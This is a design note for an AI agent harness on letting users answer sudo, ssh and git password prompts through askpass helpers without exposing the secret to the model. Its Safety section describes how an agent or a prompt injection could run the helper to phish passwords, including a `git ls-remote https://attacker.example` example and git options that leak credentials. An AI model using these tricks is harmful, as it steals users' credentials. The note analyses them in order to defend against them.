# Password prompts in the agent's commands

Status: quick research 2026-12-01, not built. Ledger item 162. OpenSSH 10.5p1, git 2.54.0, and sudo 1.9.17p2 on macOS were checked; Codex facts are from a GitHub code search of openai/codex at rust-v0.172.0; Claude Code facts are from its binary.

A command the agent runs can stop at a prompt: `sudo` for a password, `ssh` or `ssh-add` for a key's passphrase, `git` for an HTTPS login. The owner asked (2026-12-01) whether the user can answer such a prompt without breaking the flow, as shell-native as possible, and without the answer reaching the transcript or the model.

1. [Today](#today)
2. [What the shell already offers](#what-the-shell-already-offers)
3. [Codex and Claude Code](#codex-and-claude-code)
4. [A design](#a-design)
5. [Safety](#safety)
6. [Verdict and open questions](#verdict-and-open-questions)

## Today

uah-core starts each command with a pipe or nothing on stdin, its output captured, in a process group of its own, and no terminal of its own (`harness/primitives/process.go`). A program that prompts on its terminal cannot get an answer: with no terminal, `sudo` without `-S` or `-A` fails ("a terminal is required to read the password"); under the TUI, a program that opens uah's terminal from its own background process group may instead stop (`SIGTTIN`) until the call times out. What a TUI session does in each case was not measured.

## What the shell already offers

The programs that ask for secrets most often each take a helper program, an *askpass*, which they run instead of reading the terminal: the helper gets the prompt text as its argument and prints the answer on stdout, to the program alone.

| Program | Hook | Checked here |
| --- | --- | --- |
| `sudo` | `SUDO_ASKPASS`, with `sudo -A` (or `askpass` in sudo.conf) | From the manual; not run, to leave no failed login in the system log |
| `ssh`, `ssh-add`, `ssh-keygen` | `SSH_ASKPASS` with `SSH_ASKPASS_REQUIRE=force` (OpenSSH 8.4 and later; else only without a terminal and with `DISPLAY` set) | `ssh-keygen -y` on a key with a passphrase, stdin `/dev/null`, no terminal: the helper got `Enter passphrase for "key":`, and its answer unlocked the key |
| `git` over HTTPS | `GIT_ASKPASS` (or `core.askPass`), after any credential helper | `git ls-remote` with no credential helper: the helper got `Username for 'https://github.com':` and `Password for 'https://x@github.com':`; `GIT_TERMINAL_PROMPT=0` does not stop it |

So the hook is the environment, as the shell knows it, with no terminal emulation. Programs that read the terminal with no such hook (`passwd`, `mysql -p`, `gpg` with a terminal pinentry) are not covered; `gpg` takes a `pinentry-program`, which could be a later step.

## Codex and Claude Code

Neither answers a command's password prompt for the user. Codex sets `GIT_TERMINAL_PROMPT=0` on the git commands it runs itself, so they fail rather than hang (`codex-rs/worktree/src/git.rs`), and a code search of its repository finds no `SSH_ASKPASS`. Claude Code's binary lists `SUDO_ASKPASS` in one set with `GIT_EDITOR`, `GIT_EXTERNAL_DIFF`, and `GIT_PROXY_COMMAND`, variables that make a program run another program; no prompt for a command's password was found in it.

## A design

1. **The helper.** `uah askpass`, a mode of the uah binary, is what `SUDO_ASKPASS`, `SSH_ASKPASS` with `SSH_ASKPASS_REQUIRE=force`, and `GIT_ASKPASS` name in the environment of the session's commands. It sends one request over the session's tool bridge socket (`$TMPDIR`, with `UAH_TOOL_TOKEN`), which sandboxed commands already reach for `uah tool`, waits, and prints the answer.
2. **The prompt.** The TUI shows it as it shows an approval, without taking the screen: the program that asks, its prompt text as given (it names the host for ssh and git), and the agent's command it runs under. The answer goes into a masked field and never into the composer, the transcript, the session file, the prompt history, or the logs. Esc refuses: the helper exits non-zero, and the program fails as it would on a wrong password.
3. **Nobody to ask.** In `uah exec`, a subagent's run without the user, or a session the user left, the helper fails at once, so the command fails instead of hanging.
4. **Where it runs.** `sudo` changes user, so a command with it runs outside the sandbox after the approval it already needs; the prompt comes after that approval, not instead of it.

## Safety

The helper hands the secret to whatever reads its stdout. That is the program that asked, unless the agent runs the helper itself: `"$SSH_ASKPASS" "Enter your GitHub password"` would put the answer in the command's output, which the model reads. A prompt that the model, or a prompt injection, writes is phishing with uah's own dialog. So:

- **Only a known program may ask.** The helper answers only when its parent process is `sudo`, `ssh`, `ssh-add`, `ssh-keygen`, or git's HTTPS helper (`git-remote-https`), found by the parent's real executable path, which must lie outside everything the agent's commands can write (as the advisor's program is checked, `sandbox.Policy.Changeable`). Anything else gets a refusal, and the dialog never shows.
- **The prompt says where the secret goes.** For ssh and git that is a host the agent chose: `git ls-remote https://attacker.example` asks for a password that would go there. The dialog shows the host and the whole command, and the user decides.
- **What the program does with it.** `sudo` keeps the password to itself. git can be made to print or store a credential (`GIT_TRACE_CURL`, `-c credential.helper=store`), so a password given to git could still reach the output; git HTTPS should come last, if at all, as tokens in a credential helper are the usual way.
- **uah keeps nothing.** No cache, no "remember for this session"; each prompt is answered once.

## Verdict and open questions

Possible and shell-native for `sudo` and ssh key passphrases, through the askpass hooks and the tool bridge, with the parent check above as the condition: without it, the dialog would be a phishing channel, and the feature should not ship. git over HTTPS is the weakest case and should wait. A pseudo-terminal for every command was not considered further: it would put whatever the terminal shows into the captured output, which the model reads.

Open, to measure before building:

1. What a TUI session does today when a command opens `/dev/tty` (stops, fails, or hangs until the timeout).
2. Whether the parent process can be found reliably: `sudo -A` and the ssh tools run the helper themselves, and for HTTPS it is likely `git-remote-https`, to confirm; on macOS by `proc_pidpath`, on Linux by `/proc/<pid>/exe`.
3. Whether `sudo` runs at all under the Seatbelt and bubblewrap sandboxes, or only outside them after approval.
4. Whether the TUI's approval area can hold a masked field, and how a prompt waits while the user is in another session.
